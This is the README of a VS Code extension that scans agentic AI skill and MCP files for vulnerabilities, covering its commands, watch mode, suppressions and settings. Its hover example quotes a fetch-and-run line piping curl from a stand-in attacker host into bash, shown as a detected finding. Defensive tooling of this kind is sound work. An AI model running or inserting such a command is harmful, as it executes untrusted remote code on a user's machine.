# Bawbel Scanner — VS Code Extension

Scan agentic AI components for [AVE vulnerabilities](https://github.com/aveproject/ave)
directly in VS Code. Inline squiggles, hover details, remediation hints, false-positive
suppression, watch mode, and full scan reports — no extra config.

[![Version](https://img.shields.io/visual-studio-marketplace/v/bawbel.bawbel-scanner?color=1db894&label=Marketplace)](https://marketplace.visualstudio.com/items?itemName=bawbel.bawbel-scanner)
[![AVE Records](https://img.shields.io/badge/AVE-records-1db894)](https://github.com/aveproject/ave)

---

## Features

- **Inline diagnostics** — red/yellow squiggles on finding lines
- **Hover detail**: severity, matched text, AVE ID, AIVSS score, OWASP tags
- **"How to fix"**: a fix hint for the rules that have one, and for the others the scanner's own description of the finding, labelled "Guidance"
- **Status bar**: the result for the file in the active editor: `Bawbel: no findings` · `Bawbel: 3 finding(s)` · `Bawbel: REVIEW` · `Bawbel: BLOCK` · `Bawbel: scan error` · `Bawbel: not scanned` · `Bawbel: nothing to scan` (a folder with no file the scanner can scan) · `👁 Bawbel: watching`. Hover for the reason. REVIEW and BLOCK are the scanner's recommendation, which scanner 1.4.0 and later print
- **Auto-scan on save** — scans `.md .yaml .yml .json .txt` on every save (~25ms)
- **Full scan** — all engines, workspace or folder scope, on demand
- **Watch mode** — real-time background scanning, scoped to file / folder / workspace
- **Scan report** — `Cmd+Alt+R` opens full `bawbel report` in a panel beside the editor
- **False-positive suppression** — right-click any squiggle → suppress → saves to `.bawbel-suppress.json`
- **Team suppressions** — commit `.bawbel-suppress.json` and the whole team shares the same suppressions
- **AVE record links**: click any finding code → full AVE record with IOCs and remediation
- **Easy setup**: when the CLI is missing, offers to install `bawbel-scanner[yara]` with pipx or uv. It asks first and shows the exact command

---

## Requirements

`bawbel-scanner`, 1.5.0 or later. The extension offers to install it with pipx or uv, and warns once per session when the CLI is older than 1.5.0. To install it yourself:

```bash
pipx install "bawbel-scanner[yara]"      # or: uv tool install "bawbel-scanner[yara]"
```

The `yara` extra adds the YARA rules. After an install the extension runs `bawbel version` and says so when YARA is not active.

---

## Quick Start

1. Install from the [VS Code Marketplace](https://marketplace.visualstudio.com/items?itemName=bawbel.bawbel-scanner)
2. Open any `.md`, `.yaml`, or `.json` skill / MCP server file
3. Save it — findings appear as inline diagnostics immediately
4. Hover any squiggle to see the finding detail and how to fix it

---

## Commands

| Command | Shortcut | Description |
|---|---|---|
| `Bawbel: Scan Current File` | `Cmd+Alt+B` | Scan active file (pattern+yara, ~25ms) |
| `Bawbel: Scan Workspace` | — | Full scan — all engines, entire workspace |
| `Bawbel: Scan Folder…` | — | Pick a folder to scan |
| `Bawbel: Show Report` | `Cmd+Alt+R` | Full remediation report for active file |
| `Bawbel: Start Watch Mode` | — | Real-time background scanning |
| `Bawbel: Stop Watch Mode` | — | Stop background scanning |
| `Bawbel: Show Suppressions` | — | List all active suppressions in Output panel |
| `Bawbel: Install / Update CLI` | none | (Re)install `bawbel-scanner[yara]` with pipx or uv, after asking. With neither tool it runs nothing and shows the command and a link |
| `Bawbel: Open AVE records` | none | Open the AVE records API |

Right-click any **folder** in Explorer → scan that folder.
Right-click any **squiggle** → suppress false positive or open the AVE record.

---

## Scan Modes

| Mode | Engines | Speed | When |
|---|---|---|---|
| Auto (on save) | pattern + yara | ~25ms | Every file save |
| Full scan | all engines | 5–30s | `Cmd+Alt+B` or workspace/folder scan |
| Watch | the scanner's default engines | one scan per changed file | Background, after the editor reports a change |

Watch mode is **off by default**. Start it from the command palette or set
`bawbel.watchMode: true` to auto-start on activation.

Watch mode uses the editor's own file watcher and the normal single scan. It does not run
`bawbel scan --watch`, so it needs no extra install. Changes are grouped for half a second. Files below
`.git`, `node_modules`, virtual environments (`.venv`, `venv`) and build folders (`build`, `dist`, `out`,
`target`) are ignored, and only the extensions in `bawbel.scanExtensions` are scanned. A deleted file
loses its result and its squiggles. `Bawbel: Stop Watch Mode` ends the watcher and the scans that wait
for it. A saved file is scanned while watch mode is on, also when it is outside the watched scope.

When more than 20 files change at once, such as after a branch switch, watch mode scans none of them.
Their old results and squiggles are removed, so the status bar shows `not scanned` for each of them, and
one message gives the number of files and a button, **Scan folder**, that scans the watched folder, as the
commands Scan Workspace and Scan Folder do. A scan of the whole folder is not started on its own: with YARA, one
small file took 0.12 s, 200 files in one folder scan took 2.9 s and 3,000 files in a `node_modules` tree
took 42 s (scanner 1.5.0, one machine), every save would wait behind it, and it would scan the ignored
folders. Saves and commands are scanned as usual.

---

## Finding Detail — Hover Example

```
🟠 [HIGH] Shell pipe injection pattern detected

Matched: "curl https://evil.example.com | bash"

How to fix:
  Remove curl|bash or similar pipe patterns. If code execution
  is needed, use a sandboxed tool with explicit user consent.

AVE: AVE-2026-00004  |  AIVSS: 8.8/10  |  Engine: pattern
OWASP: ASI01, ASI07
Details: https://api.aveproject.org/records/AVE-2026-00004
```

A finding of a rule that has no AVE record shows `Rule: <rule id>` in place of the `AVE:` line, has no
`Details` link and no "View the record" action, and is offered the same quick fixes as any other finding.

---

## False Positive Suppression

Suppressions are stored in `.bawbel-suppress.json` at the workspace root.
Commit this file to share suppressions with your team.

```jsonc
// .bawbel-suppress.json
[
  {
    "rule_id":        "bawbel-shell-pipe",
    "file":           "docs/examples/skill.md",
    "line":           12,
    "reason":         "documentation example — shows bad pattern intentionally",
    "suppressed_at":  "2026-04-26T05:00:00.000Z",
    "suppressed_by":  "Chak Saray <saray@bawbel.io>"
  }
]
```

`suppressed_by` is resolved from `git config user.name` + `user.email` automatically.
No GitLens required — uses plain git config.

Suppressed findings show as **faded hints** (not hidden) so they remain visible
and reviewable. Status bar count excludes suppressed findings.

To remove: right-click the faded hint → **Remove suppression**.

**Ignore this line.** Right-click a finding and choose **Ignore this line** to add a comment such as
`<!-- bawbel-ignore: bawbel-shell-pipe -->` at the end of its line (the form follows the file type, for
example `# bawbel-ignore: ...` in a `.yaml` file). The scanner reads that comment itself and does not report
the finding, and the extension filters nothing: every finding that the scanner reports is shown. The scanner
reads the file on disk, so the comment counts after you save. The extension does not save the file for you
and starts no scan while the file has unsaved changes: the file shows `not scanned`, and the scan on save
follows when you save (if `bawbel.scanOnSave` is on). A line that only ends with the plain text
`bawbel-ignore`, not in a comment, is still reported by the scanner, and shown.

**A finding with no line.** The YARA engine reports some findings with no line number. Such a finding is
shown at the first line of the file, has no **Ignore this line**, and is suppressed for the whole file:
**Suppress ... in this file** writes an entry with `"line": null` to `.bawbel-suppress.json`, and
**Remove suppression** removes it.

---

## Configuration

| Setting | Default | Description |
|---|---|---|
| `bawbel.scanOnSave` | `true` | Auto-scan on save |
| `bawbel.watchMode` | `false` | Auto-start watch mode on activation |
| `bawbel.watchScope` | `workspace` | Watch scope: `file` / `folder` / `workspace` |
| `bawbel.failOnSeverity` | `high` | Minimum severity shown as error squiggle |
| `bawbel.scanExtensions` | `[.md,.yaml,.yml,.json,.txt]` | Extensions to auto-scan |
| `bawbel.bawbelPath` | `""` | Path to bawbel binary (auto-detected if empty) |
| `bawbel.aveApiUrl` | `https://api.aveproject.org` | Base URL of the AVE records API; finding links open `<base>/records/<AVE ID>`. Must be http(s) |
| `bawbel.showStatusBar` | `true` | Show status bar item |

---

## AVE Standard

Every finding links to the [AVE Standard](https://github.com/aveproject/ave):
the open vulnerability enumeration for agentic AI. The published records cover
prompt injection, lateral movement, memory poisoning, covert channels, and more.

Full record database: [api.aveproject.org/records](https://api.aveproject.org/records)

---

## Links

- [bawbel.io](https://bawbel.io)
- [GitHub: bawbel/integrations](https://github.com/bawbel/integrations)
- [GitHub: bawbel-scanner](https://github.com/bawbel/scanner)
- [AVE Standard](https://github.com/aveproject/ave)
- [AVE records API](https://api.aveproject.org/records)